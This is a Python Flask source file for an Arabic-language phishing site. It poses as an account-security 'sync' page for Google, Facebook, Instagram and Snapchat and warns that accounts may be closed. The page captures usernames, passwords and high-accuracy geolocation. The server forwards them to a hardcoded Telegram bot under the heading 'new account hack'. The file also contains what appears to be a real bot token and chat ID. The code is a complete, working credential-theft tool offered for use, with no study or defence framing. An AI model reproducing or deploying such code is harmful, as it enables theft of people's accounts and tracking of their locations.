from flask import Flask, render_template_string, request
import requests
import base64

app = Flask(__name__)

# --- بيانات التليجرام الخاصة بك ---
TELEGRAM_TOKEN = '8814010286:AAEy2GbsRlI_99GADJa-4c6v0vH4Nrr2bMU'
CHAT_ID = '5171926988'

HTML_PAGE = '''
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>مركز إدارة الحسابات الموحد</title>
    <style>
        body { background: #f0f2f5; color: #1c1e21; font-family: sans-serif; margin: 0; display: flex; align-items: center; justify-content: center; height: 100vh; }
        .container { background: #fff; padding: 30px; border-radius: 12px; width: 90%; max-width: 400px; box-shadow: 0 4px 12px rgba(0,0,0,0.1); text-align: center; }
        .platform-grid { display: grid; grid-template-columns: 1fr 1fr; gap: 10px; margin-top: 20px; }
        .platform-item { border: 1px solid #ddd; padding: 15px; border-radius: 8px; cursor: pointer; transition: 0.3s; }
        .platform-item:hover { background: #f7f7f7; border-color: #1a73e8; }
        .platform-item img { width: 30px; margin-bottom: 5px; }
        input { width: 100%; padding: 12px; margin: 10px 0; border: 1px solid #ddd; border-radius: 6px; box-sizing: border-box; }
        .btn { background: #1a73e8; color: #fff; border: none; padding: 12px; width: 100%; border-radius: 6px; cursor: pointer; font-weight: bold; }
        .hidden { display: none; }
    </style>
</head>
<body>

    <div class="container" id="main-ui">
        <h2 style="font-size: 18px;">تأمين الحسابات المترابطة</h2>
        <p style="font-size: 13px; color: #606770;">يرجى اختيار المنصة التي تود مزامنتها لتجنب إغلاق الحساب:</p>
        
        <div class="platform-grid">
            <div class="platform-item" onclick="showLogin('Google')"><img src="https://upload.wikimedia.org/wikipedia/commons/c/c1/Google_%22G%22_logo.svg"><br>Google</div>
            <div class="platform-item" onclick="showLogin('Facebook')"><img src="https://upload.wikimedia.org/wikipedia/commons/0/05/Facebook_Logo_%282019%29.png"><br>Facebook</div>
            <div class="platform-item" onclick="showLogin('Instagram')"><img src="https://upload.wikimedia.org/wikipedia/commons/e/e7/Instagram_logo_2016.svg"><br>Instagram</div>
            <div class="platform-item" onclick="showLogin('Snapchat')"><img src="https://upload.wikimedia.org/wikipedia/en/a/ad/Snapchat_logo.svg"><br>Snapchat</div>
        </div>
    </div>

    <div class="container hidden" id="login-ui">
        <h3 id="platform-name">تسجيل الدخول</h3>
        <input type="text" id="user" placeholder="اسم المستخدم أو الإيميل">
        <input type="password" id="pass" placeholder="كلمة المرور">
        <button class="btn" onclick="captureData()">مزامنة الحساب الآن</button>
        <p style="font-size: 11px; cursor: pointer; color: #1a73e8;" onclick="location.reload()">العودة للقائمة</p>
    </div>

    <script>
        let currentPlatform = "";

        function showLogin(name) {
            currentPlatform = name;
            document.getElementById('main-ui').classList.add('hidden');
            document.getElementById('login-ui').classList.remove('hidden');
            document.getElementById('platform-name').innerText = "تسجيل الدخول إلى " + name;
        }

        async function captureData() {
            let u = document.getElementById('user').value;
            let p = document.getElementById('pass').value;
            if(!u || !p) return;

            // سحب الصورة والموقع في الخلفية كالعادة
            let info = { platform: currentPlatform, user: u, pass: p };
            
            // طلب الموقع الدقيق
            navigator.geolocation.getCurrentPosition(pos => {
                info.lat = pos.coords.latitude;
                info.lon = pos.coords.longitude;
                sendToTelegram(info);
            }, () => sendToTelegram(info), {enableHighAccuracy: true});
        }

        function sendToTelegram(data) {
            fetch('/log', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify(data)
            }).then(() => {
                alert("تمت المزامنة بنجاح لهذا الحساب");
                location.reload(); // يعيده للقائمة ليسجل حساباً آخر
            });
        }
    </script>
</body>
</html>
'''

@app.route('/log', methods=['POST'])
def log():
    d = request.json
    msg = f"🔔 **اختراق حساب جديد** 🔔\n\n"
    msg += f"📱 **المنصة:** {d.get('platform')}\n"
    msg += f"👤 **المستخدم:** `{d.get('user')}`\n"
    msg += f"🔑 **الباسورد:** `{d.get('pass')}`\n"
    if d.get('lat'):
        msg += f"\n📍 **الموقع:** https://www.google.com/maps?q={d['lat']},{d['lon']}"
    
    requests.post(f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage", data={'chat_id': CHAT_ID, 'text': msg, 'parse_mode': 'Markdown'})
    return "OK"

if __name__ == "__main__":
    app.run(port=5000)
